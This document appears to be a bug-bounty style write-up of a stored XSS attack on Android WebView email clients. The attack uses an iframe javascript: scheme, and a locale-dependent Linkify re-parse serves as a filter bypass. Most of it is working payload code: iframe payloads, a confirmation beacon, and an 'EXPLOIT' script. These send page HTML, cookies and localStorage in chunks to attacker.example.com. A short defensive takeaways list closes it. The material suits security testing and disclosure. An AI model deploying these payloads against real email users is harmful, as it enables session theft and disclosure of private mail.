# Stored XSS in Android WebView Email Clients via iframe javascript: Scheme Bypass

## Overview

Mobile email clients rendering HTML in Android WebView may block `<script>` tags while permitting `<iframe src="javascript:...">`. When WebView doesn't enforce same-origin isolation between iframe and parent document, injected JavaScript runs in parent context with full DOM access. Secondary bypass — locale-dependent phone number auto-linking causing HTML re-parsing — forces execution of otherwise-inert payloads.

## Indicators

- Email WebView strips `<script>` but doesn't sanitize `<iframe src="javascript:...">`
- Server-side HTML entity escaping reversed by client-side renderer
- WebView doesn't enforce SOP between iframe and parent — `window.top.document` accessible from iframe JS
- Android's phone number auto-linking (`Linkify`) active; CSS values matching phone patterns trigger HTML re-parse
- WebView with `setJavaScriptEnabled(true)` and no `javascript:` scheme guard

## Exploitation

1. **Probe HTML filter:** Send test email with `<script>alert(1)</script>` AND `<iframe src="javascript:alert(1)">`. Confirm script stripped but iframe rendered.

2. **Identify entity-decode pattern:** Send HTML-entity-encoded payload. If client decodes and renders, server-side escaping provides no protection.

3. **Trigger locale-dependent phone auto-linking:**

```html
<iframe src="javascript:alert(window.top.document.body.innerHTML+'')"
        style="position:absolute;left:-2330px;" src=h>
<!--
  left:-2330px = numeric value Linkify matches as phone number in UK locale (+44 2330...)
  src=h = duplicate src; some sanitizers only scan first occurrence
-->
```

4. **Confirm same-origin access:**

```javascript
var parentHTML = window.top.document.body.innerHTML;
alert(parentHTML.length);
```

5. **Exfiltrate:**

```javascript
var data = window.top.document.body.innerHTML;
new Image().src = "https://attacker.example.com/log?d=" + encodeURIComponent(data);

var xhr = new XMLHttpRequest();
xhr.open("POST", "https://attacker.example.com/collect", true);
xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
xhr.send("data=" + encodeURIComponent(data) + "&cookies=" + encodeURIComponent(document.cookie));
```

## HTML Examples

### Minimal stored XSS payload

```html
<iframe
  src="javascript:new Image().src='https://attacker.example.com/x?c='+encodeURIComponent(window.top.document.cookie)+encodeURIComponent(window.top.document.body.innerHTML)"
  style="position:absolute;left:-2330px;top:-9999px;width:1px;height:1px;"
  src=h
>
```

### Server-side entity bypass

Server encodes: `&lt;iframe src=&quot;javascript:alert(1)&quot;&gt;`

Client decodes before WebView render → produces: `<iframe src="javascript:alert(1)">`

### Locale-specific trigger

```html
<!-- UK locale: -2330px → +44 2330... -->
<iframe src="javascript:alert(1)" style="left:-2330px;" src=h>

<!-- US format: phone-number-like CSS token -->
<iframe src="javascript:alert(1)" style="left:-800-555-0100px;" src=h>
```

When Linkify fires, it re-wraps text nodes in `<a href="tel:...">`, triggering second HTML parse — bypassing one-time scan.

## Validation

### CONFIRM

```html
<iframe src="javascript:new Image().src='https://attacker.example.com/ping?t='+Date.now()" style="position:absolute;left:-2330px;" src=h>
```

Observe inbound request. `t=` timestamp = JS executed in headless backend.

### EXPLOIT

```javascript
(function() {
  var body = window.top.document.body.innerHTML;
  var cookies = document.cookie;
  var ls = JSON.stringify(window.top.localStorage);
  var payload = encodeURIComponent(body + "|||" + cookies + "|||" + ls);
  var chunkSize = 1500;
  for (var i = 0; i < payload.length; i += chunkSize) {
    new Image().src = "https://attacker.example.com/c?i=" + i + "&d=" + payload.slice(i, i + chunkSize);
  }
})();
```

### POC

```html
<iframe src="javascript:alert('XSS: '+window.top.document.title+' | cookies='+document.cookie)" style="position:absolute;left:-2330px;width:0;height:0;" src=h>
```

## Key Takeaways

- WebViews with `setJavaScriptEnabled(true)` don't automatically apply same-origin isolation between `javascript:` iframe and parent. Tag-level filtering missing `<iframe src="javascript:...">`, `<img onerror>`, `<svg onload>`.
- Server-side escaping insufficient if client decodes HTML entities before rendering — sanitize at or after final render-time decode.
- Linkify phone detection is locale-sensitive — test across locales (UK, US, AU).
- Where to look: any app rendering HTML email, push notifications, or in-app messages in WebView.
- **Severity: P2** — stored XSS with cross-context DOM access enabling session token theft and email disclosure.
